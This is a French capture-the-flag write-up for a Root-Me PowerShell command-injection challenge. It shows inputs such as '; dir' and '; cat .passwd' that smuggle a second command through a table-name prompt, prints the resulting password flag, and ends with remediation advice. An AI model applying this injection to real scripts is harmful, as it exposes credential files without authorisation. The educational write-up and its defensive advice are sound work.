# [Root-Me] App - Script — Powershell - Command injection 

---

## 1. Reconnaissance

```powershell
Table to dump:
> la
Connect to the database With the secure Password: 76492d1116743f0423413b16050a53
45MgB8AFkAegB1AEEAZwBnAGEAaABBADEAKwBhAGMASwBIAGcASAB1AHUAcQBRAEEAPQA9AHwANgBmAD
QANQA2ADUAMwBiAGQANwBlAGYAYQA4AGIAMwBhAGIANAA4AGQAZQBkADQANgA4ADYANQA5AGMAMQA1AD
kAZQA2ADgAYQA5AGUAZgAyADQANAAyAGIAOQA3AGMAMQAwADAANwAxAGMAOQAyAGQAYgAyAGEANAAwAD
MANAA1ADUAYwAwAGYAYwBmADYANQA4AGUAMwAyADcAYgA0ADgANwBjADQANgA4ADYANAA4ADEAYgBhAG
YAMQA5ADAA. Backup the table la
Table to dump:
> aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa
Connect to the database With the secure Password: 76492d1116743f0423413b16050a53
45MgB8AFkAegB1AEEAZwBnAGEAaABBADEAKwBhAGMASwBIAGcASAB1AHUAcQBRAEEAPQA9AHwANgBmAD
QANQA2ADUAMwBiAGQANwBlAGYAYQA4AGIAMwBhAGIANAA4AGQAZQBkADQANgA4ADYANQA5AGMAMQA1AD
kAZQA2ADgAYQA5AGUAZgAyADQANAAyAGIAOQA3AGMAMQAwADAANwAxAGMAOQAyAGQAYgAyAGEANAAwAD
MANAA1ADUAYwAwAGYAYwBmADYANQA4AGUAMwAyADcAYgA0ADgANwBjADQANgA4ADYANAA4ADEAYgBhAG
YAMQA5ADAA. Backup the table aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa
aaaaaaaaaaaaaaaaaaaaa
```

A première vue, le programme gènère un mot de passe et affiche le nom de la table qu'on a écrit. C'est tout ce qu'on peut faire pour l'instant.

---

## 2. Tests

```powershell
Table to dump:
> ; dir
Connect to the database With the secure Password: 76492d1116743f0423413b16050a53
45MgB8AFkAegB1AEEAZwBnAGEAaABBADEAKwBhAGMASwBIAGcASAB1AHUAcQBRAEEAPQA9AHwANgBmAD
QANQA2ADUAMwBiAGQANwBlAGYAYQA4AGIAMwBhAGIANAA4AGQAZQBkADQANgA4ADYANQA5AGMAMQA1AD
kAZQA2ADgAYQA5AGUAZgAyADQANAAyAGIAOQA3AGMAMQAwADAANwAxAGMAOQAyAGQAYgAyAGEANAAwAD
MANAA1ADUAYwAwAGYAYwBmADYANQA4AGUAMwAyADcAYgA0ADgANwBjADQANgA4ADYANAA4ADEAYgBhAG
YAMQA5ADAA. Backup the table
 
 
    Directory: C:\cygwin64\challenge\app-script\ch18
 
 
Mode                LastWriteTime         Length Name
----                -------------         ------ ----
-a----       12/12/2021   9:25 AM             43 .git
-a----       11/21/2021  11:34 AM            150 .key
-a----        4/20/2020  10:50 AM             18 .passwd
------       12/12/2021   9:50 AM            574 ._perms
------       11/21/2021  11:35 AM            348 ch18.ps1

```

Mon premier test fut concluant, une injection de commande fonctionne bel et bien. en finissant la commande précédente avec un ; permet d'injecter la nôtre.

---

## 3. Exploitation

```powershell
Table to dump:
> ; cat .passwd
Connect to the database With the secure Password: 76492d1116743f0423413b16050a53
45MgB8AFkAegB1AEEAZwBnAGEAaABBADEAKwBhAGMASwBIAGcASAB1AHUAcQBRAEEAPQA9AHwANgBmAD
QANQA2ADUAMwBiAGQANwBlAGYAYQA4AGIAMwBhAGIANAA4AGQAZQBkADQANgA4ADYANQA5AGMAMQA1AD
kAZQA2ADgAYQA5AGUAZgAyADQANAAyAGIAOQA3AGMAMQAwADAANwAxAGMAOQAyAGQAYgAyAGEANAAwAD
MANAA1ADUAYwAwAGYAYwBmADYANQA4AGUAMwAyADcAYgA0ADgANwBjADQANgA4ADYANAA4ADEAYgBhAG
YAMQA5ADAA. Backup the table
*************************
SecureIEXpassword
```
Le mot de passe est en poche.

Explication :
- `La commande a fonctionné car lors de l'écriture du script, l'entrée de l'utilisateur n'est pas filtré et est peut être lu comme du powershell`
- `En y ajoutant un ; ça nous permet d'abréger la commande précédente pour en écrire une nouvelle. Cela fonctionne un peu comme l'injection SQL par exemple.`

---

## 4. Solution

Ici la solution va être de ne jamais faire confiance à l'entrée utilisateur et de filtrer tous les caractères spéciaux. 
Le lien suivant contient plusieurs solutions à cette faille : https://learn.microsoft.com/fr-fr/powershell/scripting/security/preventing-script-injection?view=powershell-7.6#ways-to-guard-against-injection-attacks


---
